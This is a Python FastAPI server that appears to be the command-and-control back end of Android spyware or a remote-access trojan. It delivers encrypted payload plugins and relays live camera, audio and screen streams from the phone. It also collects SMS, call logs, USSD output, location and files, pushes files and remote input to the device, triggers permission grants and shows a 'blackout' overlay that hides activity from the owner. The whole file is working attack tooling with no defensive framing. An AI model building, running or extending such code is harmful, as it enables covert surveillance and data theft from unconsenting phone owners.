import asyncio
import base64
import hashlib
import json
import os
import struct
import time
import uuid
from datetime import datetime
from typing import Dict, List

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Request, HTTPException, Response
from fastapi.responses import HTMLResponse, FileResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
import uvicorn

# ─────────────────────────────────────────────────────────────────────────────
# Config
# ─────────────────────────────────────────────────────────────────────────────
AES_KEY      = b"12345678901234567890123456789012"
AES_IV       = b"1234567890123456"
UA_TOKEN     = "SecureClient/1.0"
ENC_DIR      = "encrypted_payloads"
MANIFEST     = "payloads/manifest.json"
POLICY_FILE  = "payloads/policies.json"
POLL_HOLD_SEC = 5

app = FastAPI()
os.makedirs("static", exist_ok=True)
os.makedirs("templates", exist_ok=True)
app.mount("/static", StaticFiles(directory="static"), name="static")
templates = Jinja2Templates(directory="templates")

# ─────────────────────────────────────────────────────────────────────────────
# Manifest & Encryption
# ─────────────────────────────────────────────────────────────────────────────
with open(MANIFEST) as f:
    MANIFEST_DATA = json.load(f)

POLICIES = {}
if os.path.exists(POLICY_FILE):
    with open(POLICY_FILE) as f:
        POLICIES = json.load(f)

def _encrypt_all():
    os.makedirs(ENC_DIR, exist_ok=True)
    registry = {}
    for slot, meta in MANIFEST_DATA.items():
        src = meta["file"]
        if not os.path.exists(src):
            print(f"[-] slot {slot}: {src} missing — disabled")
            continue
        with open(src, "rb") as f:
            raw = f.read()
        enc = AES.new(AES_KEY, AES.MODE_CBC, AES_IV).encrypt(pad(raw, AES.block_size))
        out = os.path.join(ENC_DIR, f"{slot}.bin")
        with open(out, "wb") as f:
            f.write(enc)
        registry[slot] = {
            "slot": slot, "name": meta["name"], "stream_type": meta["stream_type"],
            "enc_path": out, "sha256": hashlib.sha256(enc).hexdigest(),
            "size": len(enc), "policy": POLICIES.get(slot, {}),
        }
        print(f"[*] slot {slot} ({meta['name']}, {meta['stream_type']}) -> {out} ({len(enc)} B)")
    return registry

PAYLOADS = _encrypt_all()

# ─────────────────────────────────────────────────────────────────────────────
# State Management
# ─────────────────────────────────────────────────────────────────────────────
CLIENTS = {}
CLIENT_PERMISSIONS = {}
PERMISSION_REQUESTS = []
SLOT_CAMERA_FACING = {}
INPUT_QUEUE = {}
PHONE_COMMANDS = {}
BLACKOUT_IMAGE = None
LIVE_LOCATIONS = {}
FILE_LISTS = {}
FILE_DOWNLOAD_REQ = {}
FILE_UPLOAD_DATA = {}
TEXT_LOGS = {}
GALLERY_DIR = "blackout_gallery"
os.makedirs(GALLERY_DIR, exist_ok=True)

def _now():
    return datetime.utcnow().isoformat(timespec="seconds") + "Z"

class SlotState:
    def __init__(self, slot):
        self.slot = slot
        self.state = "idle"
        self.pending = None
        self.updated = time.time()

STATES = {slot: SlotState(slot) for slot in PAYLOADS}

def _set_state(slot, new_state, pending=None):
    st = STATES[slot]
    st.state = new_state
    if pending is not None:
        st.pending = pending
    st.updated = time.time()

# ─────────────────────────────────────────────────────────────────────────────
# WebSocket handler
# ─────────────────────────────────────────────────────────────────────────────
active_phone_streams: Dict[str, WebSocket] = {}
active_browser_streams: Dict[str, List[WebSocket]] = {}

@app.websocket("/ws/stream/{slot}")
async def websocket_stream(websocket: WebSocket, slot: str):
    await websocket.accept()
    
    is_phone = websocket.query_params.get("role") == "phone"

    if is_phone:
        if slot in active_phone_streams:
            try:
                await active_phone_streams[slot].close()
            except:
                pass
        active_phone_streams[slot] = websocket
        print(f"[*] 📱 PHONE connected (slot {slot})")
    else:
        if slot not in active_browser_streams:
            active_browser_streams[slot] = []
        active_browser_streams[slot].append(websocket)
        print(f"[*] 💻 BROWSER connected (slot {slot})")

    try:
        while True:
            data = await websocket.receive()
            
            # ── BINARY DATA (camera/audio/screen frames) ──
            if "bytes" in data and data["bytes"] is not None:
                if is_phone and slot in active_browser_streams:
                    dead = []
                    for b in active_browser_streams[slot]:
                        try:
                            await b.send_bytes(data["bytes"])
                        except:
                            dead.append(b)
                    for b in dead:
                        active_browser_streams[slot].remove(b)
                continue

            # ── TEXT DATA (commands, logs, USSD) ──
            if "text" in data and data["text"] is not None:
                try:
                    msg = json.loads(data["text"])
                except json.JSONDecodeError:
                    continue
                
                msg_type = msg.get("type", "")
                
                if is_phone:
                    # Phone → Server → Browsers
                    if slot not in active_browser_streams:
                        continue
                    
                    if msg_type == "log":
                        if slot not in TEXT_LOGS: TEXT_LOGS[slot] = []
                        TEXT_LOGS[slot].append({"ts": _now(), "line": msg.get("data","")})
                        for b in active_browser_streams[slot]:
                            try:
                                await b.send_text(json.dumps({"type": "log", "data": msg.get("data","")}))
                            except:
                                pass
                    
                    elif msg_type == "ussd":
                        if slot not in TEXT_LOGS: TEXT_LOGS[slot] = []
                        TEXT_LOGS[slot].append({"ts": _now(), "line": "[USSD] " + msg.get("text","")})
                        for b in active_browser_streams[slot]:
                            try:
                                await b.send_text(json.dumps({"type": "ussd", "text": msg.get("text","")}))
                            except:
                                pass
                    
                    elif msg_type in ("sms_item", "call_item"):
                        for b in active_browser_streams[slot]:
                            try:
                                await b.send_text(json.dumps(msg))
                            except:
                                pass
                
                else:
                    # Browser → Server → Phone
                    if slot in active_phone_streams:
                        await active_phone_streams[slot].send_text(json.dumps(msg))
                        print(f"[*] Forwarded to phone: {msg_type}")
                    else:
                        await websocket.send_text(json.dumps({
                            "type": "log",
                            "data": "[error] Phone WS not connected"
                        }))
    
    except WebSocketDisconnect:
        pass
    except Exception as e:
        print(f"[-] WS error slot {slot}: {e}")
    finally:
        if is_phone:
            if slot in active_phone_streams and active_phone_streams[slot] == websocket:
                del active_phone_streams[slot]
                print(f"[-] 📱 PHONE disconnected (slot {slot})")
        else:
            if slot in active_browser_streams and websocket in active_browser_streams[slot]:
                active_browser_streams[slot].remove(websocket)
                print(f"[-] 💻 BROWSER disconnected (slot {slot})")

# ─────────────────────────────────────────────────────────────────────────────
# Standard HTTP Endpoints
# ─────────────────────────────────────────────────────────────────────────────
@app.get("/api/v1/payloads")
def list_payloads():
    return {"payloads": [{
        "slot": m["slot"], "name": m["name"],
        "stream_type": m["stream_type"], "size": m["size"], "sha256": m["sha256"],
    } for m in PAYLOADS.values()]}

@app.get("/api/v1/get-plugin/{slot}")
def get_plugin(slot: str, request: Request):
    if UA_TOKEN not in request.headers.get("user-agent", ""):
        raise HTTPException(status_code=403)
    meta = PAYLOADS.get(slot)
    if not meta: raise HTTPException(status_code=404)
    return FileResponse(meta["enc_path"], media_type="application/octet-stream")

@app.get("/api/v1/poll")
async def poll(client_id: str = None, request: Request = None):
    if not client_id or (client_id not in CLIENTS and not client_id.isdigit()):
        new_id = str(uuid.uuid4())[:8]
        CLIENTS[new_id] = {"ip": request.client.host, "last_seen": time.time()}
        print(f"[+] Client connected: {new_id} ({request.client.host})")
        return {"command": "register", "client_id": new_id}

    CLIENTS[client_id] = {"ip": request.client.host, "last_seen": time.time()}

    for req in list(PERMISSION_REQUESTS):
        if req[0] == client_id:
            PERMISSION_REQUESTS.remove(req)
            return {"command": "grant", "permission": req[1]}

    for slot_with_input in INPUT_QUEUE:
        if len(INPUT_QUEUE[slot_with_input]) > 0:
            action = INPUT_QUEUE[slot_with_input].pop(0)
            return {"command": "input", "slot": slot_with_input, "action": action}

    start_time = time.time()
    while time.time() - start_time < POLL_HOLD_SEC:
        for slot, st in STATES.items():
            if st.pending is not None:
                cmd = st.pending
                st.pending = None
                st.updated = time.time()
                if cmd == "load_blackout":
                    return {"command": "load_blackout", "slot": slot, "image": BLACKOUT_IMAGE}
                return {"command": cmd, "slot": slot}
        await asyncio.sleep(1.0)
        
    return {"command": "idle"}

@app.get("/api/v1/dex_poll/{slot}")
async def dex_poll(slot: str):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)

    if slot in PHONE_COMMANDS and len(PHONE_COMMANDS[slot]) > 0:
        return {"command": "phone_action", "action": PHONE_COMMANDS[slot].pop(0)}
        
    if slot in FILE_DOWNLOAD_REQ and len(FILE_DOWNLOAD_REQ[slot]) > 0:
        return {"command": "file_req", "action": FILE_DOWNLOAD_REQ[slot].pop(0)}
        
    if slot in FILE_UPLOAD_DATA and len(FILE_UPLOAD_DATA[slot]) > 0:
        return {"command": "file_upload", "file": FILE_UPLOAD_DATA[slot].pop(0)}

    st = STATES[slot]
    if st.pending is not None:
        cmd = st.pending
        st.pending = None
        if cmd == "load_blackout":
            return {"command": "load_blackout", "slot": slot, "image": BLACKOUT_IMAGE}
        return {"command": cmd, "slot": slot}
            
    return {"command": "idle"}

@app.get("/api/v1/connections")
def list_connections():
    now = time.time()
    active = {k: v for k, v in CLIENTS.items() if now - v["last_seen"] < 65}
    return {"connections": [
        {
            "id": k, "ip": v["ip"], "last_seen": round(now - v["last_seen"], 1),
            "permissions": CLIENT_PERMISSIONS.get(k, [])
        } for k, v in active.items()
    ]}

@app.post("/api/v1/permissions/{client_id}")
async def update_permissions(client_id: str, request: Request):
    data = await request.json()
    CLIENT_PERMISSIONS[client_id] = data.get("granted", [])
    return {"ok": True}

@app.post("/api/v1/trigger-permission/{client_id}/{perm}")
def trigger_perm(client_id: str, perm: str):
    PERMISSION_REQUESTS.append((client_id, perm))
    return {"ok": True}

@app.post("/api/v1/telemetry/{slot}")
async def telemetry(slot: str, request: Request):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)
    data = await request.json()
    line = data.get("status") or data.get("line") or json.dumps(data)

    if line in ("started", "running"): _set_state(slot, "running")
    elif line in ("stopped", "stopping"): _set_state(slot, "stopped")
    
    # Also store in TEXT_LOGS for USSD detection
    if slot not in TEXT_LOGS: TEXT_LOGS[slot] = []
    TEXT_LOGS[slot].append({"ts": _now(), "line": line})
    
    return {"ok": True, "state": STATES[slot].state}

# ─────────────────────────────────────────────────────────────────────────────
# Operator Endpoints
# ─────────────────────────────────────────────────────────────────────────────
@app.post("/api/v1/trigger/{slot}")
def trigger_slot(slot: str):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)
    _set_state(slot, "triggered", pending="load")
    return {"ok": True, "slot": slot, "state": "triggered"}

@app.post("/api/v1/trigger/{slot}/stop")
def trigger_stop(slot: str):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)
    _set_state(slot, "stopped", pending="stop")
    return {"ok": True, "slot": slot, "state": "stopped"}

@app.get("/api/v1/state")
def state_all():
    return {"slots": [
        {
            "slot": s.slot, "name": PAYLOADS[s.slot]["name"],
            "stream_type": PAYLOADS[s.slot]["stream_type"],
            "state": s.state, "pending": s.pending, "since": round(time.time() - s.updated, 1),
        } for s in STATES.values()
    ]}

@app.post("/api/v1/camera/flip/{slot}")
def flip_camera(slot: str):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)
    current = SLOT_CAMERA_FACING.get(slot, "back")
    new_facing = "front" if current == "back" else "back"
    SLOT_CAMERA_FACING[slot] = new_facing
    _set_state(slot, "running", pending="flip")
    return {"ok": True, "facing": new_facing}

@app.post("/api/v1/input/{slot}")
async def send_input(slot: str, request: Request):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)
    data = await request.json()
    if slot not in INPUT_QUEUE:
        INPUT_QUEUE[slot] = []
    INPUT_QUEUE[slot].append(data)
    return {"ok": True}

# ─────────────────────────────────────────────────────────────────────────────
# Blackout Gallery
# ─────────────────────────────────────────────────────────────────────────────
@app.post("/api/v1/blackout/upload")
async def upload_blackout(request: Request):
    data = await request.json()
    img_base64 = data.get("image")
    if not img_base64:
        raise HTTPException(status_code=400)
    
    img_id = str(uuid.uuid4())[:8] + ".jpg"
    file_path = os.path.join(GALLERY_DIR, img_id)
    with open(file_path, "wb") as f:
        f.write(base64.b64decode(img_base64))
    return {"ok": True, "id": img_id}

@app.get("/api/v1/blackout/gallery")
def get_blackout_gallery():
    images = []
    for filename in os.listdir(GALLERY_DIR):
        if filename.endswith(".jpg") or filename.endswith(".png"):
            file_path = os.path.join(GALLERY_DIR, filename)
            with open(file_path, "rb") as f:
                b64 = base64.b64encode(f.read()).decode('utf-8')
                images.append({"id": filename, "data": b64})
    return {"images": images}

@app.post("/api/v1/blackout/apply/{slot}")
async def apply_blackout(slot: str, request: Request):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)
    data = await request.json()
    img_id = data.get("id")
    
    file_path = os.path.join(GALLERY_DIR, img_id)
    if not os.path.exists(file_path):
        raise HTTPException(status_code=404, detail="Image not found")

    with open(file_path, "rb") as f:
        image_b64 = base64.b64encode(f.read()).decode('utf-8')

    if slot in active_phone_streams:
        ws = active_phone_streams[slot]
        await ws.send_text(json.dumps({"command": "blackout_start", "image": image_b64}))
        return {"ok": True, "msg": "Sent over WebSocket"}
    return {"ok": True, "msg": "Phone not connected via WS"}

@app.post("/api/v1/blackout/stop/{slot}")
async def stop_blackout(slot: str):
    if slot in active_phone_streams:
        ws = active_phone_streams[slot]
        await ws.send_text(json.dumps({"command": "blackout_stop"}))
        return {"ok": True, "msg": "Stop sent over WebSocket"}
    return {"ok": True, "msg": "Phone not connected via WS"}

# ─────────────────────────────────────────────────────────────────────────────
# Location
# ─────────────────────────────────────────────────────────────────────────────
@app.post("/api/v1/location/{slot}")
async def update_location(slot: str, request: Request):
    if slot not in PAYLOADS: raise HTTPException(status_code=404)
    data = await request.json()
    if data and "lat" in data and "lng" in data:
        LIVE_LOCATIONS[slot] = {"lat": data["lat"], "lng": data["lng"], "ts": time.time()}
    return {"ok": True}

@app.get("/api/v1/location/{slot}")
def get_location(slot: str):
    return LIVE_LOCATIONS.get(slot, {})

# ─────────────────────────────────────────────────────────────────────────────
# Files
# ─────────────────────────────────────────────────────────────────────────────
@app.post("/api/v1/files/request_list/{slot}")
async def request_list(slot: str, request: Request):
    if slot not in FILE_DOWNLOAD_REQ: FILE_DOWNLOAD_REQ[slot] = []
    FILE_DOWNLOAD_REQ[slot].append({"action": "list", "path": (await request.json()).get("path")})
    return {"ok": True}

@app.post("/api/v1/files/upload/{slot}")
async def upload_to_phone(slot: str, request: Request):
    data = await request.json()
    if slot not in FILE_UPLOAD_DATA: FILE_UPLOAD_DATA[slot] = []
    FILE_UPLOAD_DATA[slot].append({"name": data.get("name"), "data": data.get("data")})
    return {"ok": True}

@app.post("/api/v1/files/list/{slot}")
async def upload_file_list(slot: str, request: Request):
    FILE_LISTS[slot] = (await request.json()).get("files", [])
    return {"ok": True}

@app.get("/api/v1/files/list/{slot}")
def get_file_list(slot: str):
    return {"files": FILE_LISTS.get(slot, [])}

@app.post("/api/v1/files/download/{slot}")
async def request_file_download(slot: str, request: Request):
    path = (await request.json()).get("path")
    if slot not in FILE_DOWNLOAD_REQ: FILE_DOWNLOAD_REQ[slot] = []
    FILE_DOWNLOAD_REQ[slot].append({"action": "download", "path": path})
    return {"ok": True}

@app.post("/api/v1/files/data/{slot}")
async def receive_file_data(slot: str, request: Request):
    data = await request.json()
    os.makedirs("downloads", exist_ok=True)
    with open(f"downloads/{data.get('name')}", "wb") as f:
        f.write(base64.b64decode(data.get("data")))
    return {"ok": True}

# ─────────────────────────────────────────────────────────────────────────────
# Frontend
# ─────────────────────────────────────────────────────────────────────────────
@app.get("/")
def console(request: Request):
    return templates.TemplateResponse(request=request, name="console.html")

if __name__ == "__main__":
    os.makedirs("raw_payloads", exist_ok=True)
    os.makedirs(ENC_DIR, exist_ok=True)
    uvicorn.run(app, host="0.0.0.0", port=5000)